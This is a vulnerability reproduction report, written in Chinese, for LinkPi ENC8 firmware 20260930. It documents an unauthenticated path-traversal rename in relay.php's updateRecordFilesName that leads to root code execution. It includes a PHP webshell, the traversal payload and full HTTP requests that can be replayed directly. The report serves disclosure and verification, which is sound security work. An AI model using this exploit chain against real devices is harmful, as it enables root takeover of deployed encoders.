# VULN-relay-updaterecordfilesname-traversal-rce —— LinkPi ENC8 20260930 `relay.php` `Root::updateRecordFilesName` 目录重命名穿越（U 盘目录移到 webroot → PHP webshell，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC8（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`）
- 组件：`/link/webflex/link/ctx/root.php` `Root::updateRecordFilesName()`（+ `createStorageFolder`、`uploadStorage.php` 辅助）
- 根因：
  - `Root::updateRecordFilesName()` 对 `newName` 未做 `resolveUsbPath()` 校验（`Root` 里唯一漏掉的方法），直接 `rename()` `/root/usb/<old>` → `/link/` 下的相对路径，`../../link/webflex/<x>` 可把 U 盘目录搬进 webroot。
  - `createStorageFolder` + `uploadStorage.php` 能把任意内容（含 PHP）放到 `/root/usb/<dir>/x.php`（该目录不在 webroot，不可执行）；之后被 rename 到 webflex 即执行。
- 触发：三步未认证：`POST /link/relay.php root/createStorageFolder` + `POST /link/upd/uploadStorage.php` 传 `x.php` → `POST /link/relay.php root/updateRecordFilesName` `newName=../../link/webflex/upr_<x>` → `GET /upr_<x>/x.php?c=id`。
- 可观察现象（实测）：
  - 对照：`/upr_<x>/x.php` 触发前 404；`/usb/upr_<x>/x.php` 404（不可执行）。
  - rename 返回 `重命名成功`；`GET /upr_<hex>/x.php?c=id` 返回 `UPREN_RV-...|REMOTE=192.168.65.1|uid=0(root)`。
  - `/usb/` 列表不再含该目录（已移出 /root/usb）。
- 证据：`evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`（102 帧，sha256 `fc4ac6979fddb99b5d08b1459faba758345b114b85de96be33fb5dafef188aee`）、`poc/VULN-relay-updaterecordfilesname-traversal-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。`/root/usb` 目录存在（镜像内存在，出厂即 `/files/`、`/usb/` 的 alias 目标；无 U 盘时 `is_dir('/root/usb')` 仍为真）。触发条件：能访问 Web 端口 80。
- 不需要会话、Digest 或任何凭据。
- 根因独立性：CVE-2026-155911 是 `delResFile` 的 `exec('rm ...')` 命令注入；`VULN-relay-saveconfigfile-filewrite-rce` 是 `saveConfigFile` 任意文件直写；`VULN-uploadres-traversal-rce` 是上传接口的穿越；本条是 `updateRecordFilesName` 的目录 rename 穿越（非写文件、非 exec）。
- 辅助步骤 `createStorageFolder`/`uploadStorage.php` 本身不越界（`uploadStorage` 拒绝 `..`、`/usb/*.php` 不执行）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc8-20260930.zip`（192,649,996 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc8-20260930.zip`）
  - zip sha256：`9dcaa18776e9d6cab4d77a2f763469c03c10de737b1f1d67b903477c53aad37a`
  - `rootfs.ext4`（Android sparse ext4，392,832,984 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`70a15c70036fb29b8e7e3ab6ae079de30ee54d2caf8982515e1d8dd58ca0462e`
  - sparse→raw（`sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`7f9021d29f1eaf40a0c2c07ac4964e7db77c0679ba2a8dad384101ee2c9f2a48`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC4 SS528 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware}.json`、`link/config/default/{board,config,group,hardware}.json`、
    `link/config/edid/edid.bin`、`link/config/fac`、`link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`（全部 PHP）、`/link/shell`、`/link/bin`、`/link/script`、`/usr/nginx`、`/usr/php` **逐字节一致**
    → 既有的 20 条迁移 VULN 根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-enc8:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；vendor 二进制为 aarch64（glibc 2.29）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（容器内 `127.0.0.1:8888/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头 `X-Powered-By`）、
    php-fpm 以 root（`-R`）。
  - vendor nginx/php-fpm 是 UPX 3.94 打包的 aarch64 二进制，在本 arm64 VM 上原生执行 SIGILL
    （与 ENC4 HI3531DV200 交付同一现象），因此容器入口用 `qemu-aarch64-static` 运行，参数与
    `/link/shell/init/service.sh` 一致：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - vendor `/usr/nginx/sbin/nginx` 原样改名为 `nginx.vendor`，原路径放 qemu shim
    （`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`），使 PHP 的
    `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')`（`link/webflex/link/ctx/root.php:223`）
    仍运行同一 vendor 二进制。
  - 入口以带 `nginx: master process` 串的 qemu 路径名（symlink）启动 master：qemu-user 下
    /proc/<pid>/cmdline 是 qemu 自己的 argv，vendor nginx 的 setproctitle 只在 guest 内存里，
    `ps -ef` 看不到；vendor `/link/script/shell/mk_nginx_dev.sh` 的 `procExists nginx`
    以 `ps -ef | grep 'nginx: master process'` 判定 reload 还是启动，真机 nginx 原生运行时该串可见。
    该适配不改厂商文件、不改脚本，只补回 qemu-user 丢失的进程标题。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，关键字 LinkPi）。
- **与 ENC4 SS528 20260930 的差异**：
  1. 同芯片（SigmaStar SS528V100，aarch64 / glibc 2.29），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同：`hardware.json` 的 `model`/`fac` 为 `ENC8`、`interfaceV` 为 HDMI-1..HDMI-8（8 路 HDMI）、
     `capability.maxInput=4K30` / `maxOutput=4K60` / `extraVo=VGA` / `decode.channels=8`、
     `gpio.name=gpio25_1` / `gpio.mux=bspmm 0x010FF0048 0x0` / `gpio.index=201`（`gpio.type` 仍 `sysfs`）；
     `board.json` 为 HDMI-1..HDMI-8 输入 + HDMI-OUT/Line-In/Line-Out 音频口；`link/config/edid/edid.bin` 不同；
     `config.json` 73,473 字节；`group.json` 的 `type` 为 `ENC8`；无 `/link/config/led` 目录；
  3. BusyBox 为 **v1.31.1**（2023-01-30）—— 其 `tar` 拒绝创建穿越的 symlink 成员；
  4. `/link/bin/Monitor` 存在（`/RPC6` 反代 127.0.0.1:7020）；`libLinkBase.so.1.0.0` 的
     `JsonRPCServer::call` @0x33e60（aarch64，2544 字节）空指针路径仍在（见 `VULN-jsonrpc-null-deref-dos`）；
  5. daemon 集合与 ENC4 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc8_20260930 linkpi-enc8:20260930
PORT=$(docker port linkpi_enc8_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-updaterecordfilesname-traversal-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-updaterecordfilesname-traversal-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /upr_d1253aab/x.php` | 404 |  |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 57 | `GET /usb/upr_d1253aab/x.php?c=id` | 404 |  |
| 70 | `POST /link/relay.php` | 200 |  |
| 83 | `GET /upr_d1253aab/x.php?c=id` | 200 |  |
| 95 | `GET /usb/` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-dceb8e01716ded983e76f73c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=6ea5f58490df7e825bcb1c3a5631bd28; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /upr_<hex>/x.php` → 404

```http
GET /upr_d1253aab/x.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-dceb8e01716ded983e76f73c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：`POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-dceb8e01716ded983e76f73c
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "upr_d1253aab"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=5d16d908fe8ec34f8bf2e4be0f9233e8; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：上传：未认证 `POST /link/upd/uploadStorage.php`（multipart，写 `x.php` 到该目录）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 435
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----lptravd41aa1d504f04a78a7fb700f4dc7b02f
X-Repro-Nonce: RV-dceb8e01716ded983e76f73c
Connection: close

------lptravd41aa1d504f04a78a7fb700f4dc7b02f
Content-Disposition: form-data; name="path"

upr_d1253aab
------lptravd41aa1d504f04a78a7fb700f4dc7b02f
Content-Disposition: form-data; name="file"; filename="x.php"
Content-Type: application/octet-stream

<?php echo "UPREN_RV_dceb8e01716ded983e76f73c_d1253aab|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|"; system($_GET["c"] ?? "id"); ?>
------lptravd41aa1d504f04a78a7fb700f4dc7b02f--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=7dcc34166a4ff0d9b88b37a3c5888410; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 5 步：路径穿越重命名：`POST /link/relay.php` → `root/updateRecordFilesName`，`newName=../../link/webflex/upr_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 121
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-dceb8e01716ded983e76f73c
Connection: close

{"url": "root/updateRecordFilesName", "data": {"lastName": "upr_d1253aab", "newName": "../../link/webflex/upr_d1253aab"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=4628a4bfd54a22355a8ebaa3481e2890; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 6 步：读回：`GET /upr_<hex>/x.php?c=id` → 200，`uid=0(root)`

```http
GET /upr_d1253aab/x.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-dceb8e01716ded983e76f73c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPREN_RV_dceb8e01716ded983e76f73c_d1253aab|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 7 步：`GET /usb/` → 200（目录已不在了：被移入 webflex）

```http
GET /usb/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-dceb8e01716ded983e76f73c
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
]
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-updaterecordfilesname-traversal-rce.pcap`：**102 帧**；sha256 `fc4ac6979fddb99b5d08b1459faba758345b114b85de96be33fb5dafef188aee`
- nonce：`RV-dceb8e01716ded983e76f73c`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57827`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /upr_d1253aab/x.php is 404 before trigger: HTTP 404 body='File not found.'` |
| PASS | `setup: createStorageFolder + uploadStorage.php place /root/usb/upr_d1253aab/x.php: mkdir HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "创建成功"' ; upload HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "上传成功"'` |
| PASS | `control: GET /usb/upr_d1253aab/x.php -> 404 (not executable before the move): HTTP 404 body='File not found.'` |
| PASS | `trigger: POST /link/relay.php root/updateRecordFilesName newName='../../link/webflex/upr_d1253aab' -> 重命名成功: HTTP 200 body='{\n    "data": "",\n    "status": "success",\n    "msg": "重命名成功"\n}'` |
| PASS | `readback: GET /upr_d1253aab/x.php?c=id runs as root and echoes run marker: HTTP 200 body='UPREN_RV_dceb8e01716ded983e76f73c_d1253aab/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: non-loopback client address (PHP REMOTE_ADDR via webshell): REMOTE_ADDR='192.168.65.1'` |
| PASS | `verify: /usb/ no longer lists upr_d1253aab (directory moved out of /root/usb): HTTP 200 /usb/ body='[\r\n]'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机有 U 盘/多分区时的挂载点差异。
- `newName` 落在 `/root/usb` 外但非 webroot 的其它后果（如移动 `/link/config` → DoS）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-updaterecordfilesname-traversal-rce.md`
